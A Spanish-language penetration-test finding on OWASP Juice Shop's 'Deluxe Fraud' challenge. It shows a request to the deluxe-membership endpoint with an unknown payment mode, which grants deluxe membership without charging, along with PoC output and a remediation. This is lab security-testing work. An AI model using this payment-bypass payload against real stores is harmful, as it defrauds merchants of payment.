---
type: finding
target: juice-shop
slug: 09-deluxe-sin-pago
class: business-logic
owasp: A04:2021 Insecure Design
challenge: Deluxe Fraud
severity: Medium
status: valid
created: 2026-12-22
---

# Membresía deluxe sin pago

## Resumen
El código cobra si `paymentMode` es `wallet` o `card`. Con cualquier otro valor no cobra, pero concede la membresía igualmente.

## Ubicación
- **Endpoint:** `POST /rest/deluxe-membership`
- **Parámetro / campo:** paymentMode
- **Precondición:** cuenta de cliente

## Pasos de reproducción
Con Juice Shop v20.5.0 en `http://localhost:3000`:
```bash
bash Projects/juice-shop/findings/poc/09-deluxe-sin-pago.sh
```

Petición clave:
```http
POST /rest/deluxe-membership HTTP/1.1
Host: localhost:3000
Authorization: Bearer <token>
Content-Type: application/json

{"paymentMode":"ninguno"}
```

**Payload:**
```text
"paymentMode":"ninguno"
```

## Evidencia
Salida real de la PoC (`evidencia/09-deluxe-sin-pago.txt`):
```text
ANTES   id=40 email=test-d-1797970514@lab.local role=customer
PRECIO  {"membershipCost":49}
CONTROL paymentMode=wallet (saldo 0) -> {"status":"error","error":"Insuffienct funds in Wallet"}
ATAQUE  paymentMode=ninguno          -> {"status":"success"}
DESPUES id=40 email=test-d-1797970514@lab.local role=deluxe
NUEVO LOGIN id=40 email=test-d-1797970514@lab.local role=deluxe
RETO Deluxe Fraud: RESUELTO
```
- **Caido:** petición 478, registrada en la pestaña Findings.
- Al reproducirlo con `PROXY`, filtra tus peticiones con `req.raw.cont:"wapt-09"`.

## Impacto
Pérdida económica directa: se obtiene gratis un producto de 49 unidades.

## Qué no funciona
- `wallet` sin saldo se rechaza (control): el cobro funciona en los casos previstos.

## Por qué funciona
No hay payload "mágico": se rompe una suposición. Pregunta siempre qué pasa con el caso que el programador no escribió.

## Remediación
Rechazar por defecto los modos desconocidos y cambiar el rol solo tras un cobro confirmado.

## Validación
VERDICT: VALID
SEVERITY: Medium
CONFIDENCE: high
REASONING: Reproducido por el revisor con peticiones propias y control negativo.
